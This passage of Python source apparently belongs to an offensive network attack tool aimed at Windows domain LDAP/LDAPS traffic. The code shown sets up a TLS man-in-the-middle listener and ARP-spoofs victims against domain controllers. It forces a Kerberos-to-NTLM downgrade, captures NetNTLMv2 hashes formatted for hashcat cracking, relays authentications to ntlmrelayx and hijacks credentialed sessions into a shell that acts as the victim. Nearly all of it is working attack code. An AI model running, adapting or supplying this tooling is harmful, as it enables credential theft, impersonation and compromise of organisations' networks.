        self._seen.add(key)
        line = (f"{user}::{domain}:{self.srv_challenge.hex()}:"
                f"{ntproof.hex()}:{blob.hex()}")
        if not user:
            cred.info("  >>> [LDAP] NetNTLMv2 WITHOUT user (domain=%s) - client without NTLM creds "
                      "(downgraded Kerberos-only?): hash NOT crackable  (host=%s)",
                      domain, peer)
            cred.info("      (ignored for cracking) %s", line)
            return
        cred.info("  >>> [LDAP] NetNTLMv2  %s\\%s   (host=%s)", domain, user, peer)
        cred.info("      hashcat -m 5600 : %s", line)


# --------------------------------------------------------------------------- #
# Entry point
# --------------------------------------------------------------------------- #
def run(args):
    targets = exclude_targets(expand_targets(args.targets), args.exclude)
    ports = [int(p) for p in args.ports.split(",")]
    log.info("[*] LDAPS mode  ports=%s  strip=%s  %d target(s)",
             ports, args.strip, len(targets))

    dc_map = {}                                    # --dc IP:PFX (multi-DC : 1 cert par IP)
    for entry in getattr(args, "dc", []) or []:
        ip, sep, path = entry.partition(":")
        ip, path = ip.strip(), path.strip()
        if not sep or not ip or not path:
            raise SystemExit(f"[!] --dc expected format IP:PFX (got: {entry!r})")
        dc_map[ip] = (path, args.pfx_pass)

    certstore = CertStore(args.certdir, args.cert, args.key, args.pfx, args.pfx_pass,
                          dc_map=dc_map)
    LdapConn.certstore = certstore
    LdapConn.server_ctx = certstore.base_context()
    LdapConn.strip = args.strip
    LdapConn.spnego_downgrade = getattr(args, "spnego_downgrade", False)
    if LdapConn.spnego_downgrade:
        log.info("[SPNEGO] Kerberos->NTLM downgrade enabled - captures NetNTLMv2 of "
                 "domain-joined clients (fails if mechListMIC enforced)")
    LdapConn.keep_hijack = getattr(args, "keep_hijack", False)
    if LdapConn.keep_hijack:
        log.info("[HIJACK] --keep-hijack: seizing EVERY credentialed connection "
                 "(no per-identity dedup)")
    if getattr(args, "ldap_shell", None) is not None:
        # Multi-session interactive shell: seizes credentialed binds whose post-bind is in
        # cleartext (no GSS seal -> LDAPS case, NTLM AND Kerberos), passes the AP-REQ/Type3 verbatim
        # (mechListMIC/MIC intact), and acts AS the victim. Deduplication per identity.
        if args.relay_to:
            sys.exit("[!] --ldap-shell is incompatible with --relay-to")
        LdapConn.shell_mode = True
        LdapConn.ldap_shell = LdapShell(args.ldap_shell)
        log.warning("[SHELL] multi-session LDAP shell (NTLM & Kerberos): seizing every "
                    "credentialed UNSEALED bind (rides the session WITHOUT touching the MIC) "
                    "-> shell on :%d (connect: nc <attacker> %d ; 'sessions' / 'use <id>')",
                    args.ldap_shell, args.ldap_shell)
    elif args.relay_to:
        h, _, p = args.relay_to.partition(":")
        LdapConn.relay_to = (h, int(p or 389))
        log.info("[RELAY] NTLM binds relayed to ntlmrelayx ldaprelayserver %s "
                 "(PR #2026)", LdapConn.relay_to)

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", args.proxy_port))
    srv.listen(100)
    log.info("[TLS] LDAP MITM listening on :%d (ESC17 cert)", args.proxy_port)

    only_set = {i.strip() for i in (args.only_ips or "").split(",") if i.strip()}
    only_set |= set(dc_map)                         # the --dc IPs are intercepted
    only_ips = sorted(only_set) or None
    if only_ips:
        log.info("[NET] targeted DCs: %s", ", ".join(only_ips))
    redirect = NetRedirect(ports, args.proxy_port, only_ips)
    shutdown = Shutdown()
    spoofer = None

    def accept_loop():
        while not shutdown.stopping():
            try:
                LdapConn(srv.accept()[0]).start()
            except OSError:
                break

    redirect.enable()
    shutdown.register(lambda: srv.close())
    shutdown.register(redirect.disable)
    if not args.no_arp:
        # also poison the victims AGAINST the DCs (intra-/24 LDAP traffic = direct L2,
        # does not go through the gateway) - see the RDP mode.
        spoofer = ARPSpoofer(targets, args.gateway, args.interface,
                             extra_peers=only_ips)
        spoofer.start()
        shutdown.register(spoofer.stop)

    threading.Thread(target=accept_loop, daemon=True).start()
    log.info("[*] Waiting for LDAP binds... (Ctrl-C to stop)")
    log.info("[*] Credentials -> %s/credentials.txt", args.logdir)
    shutdown.serve_forever()
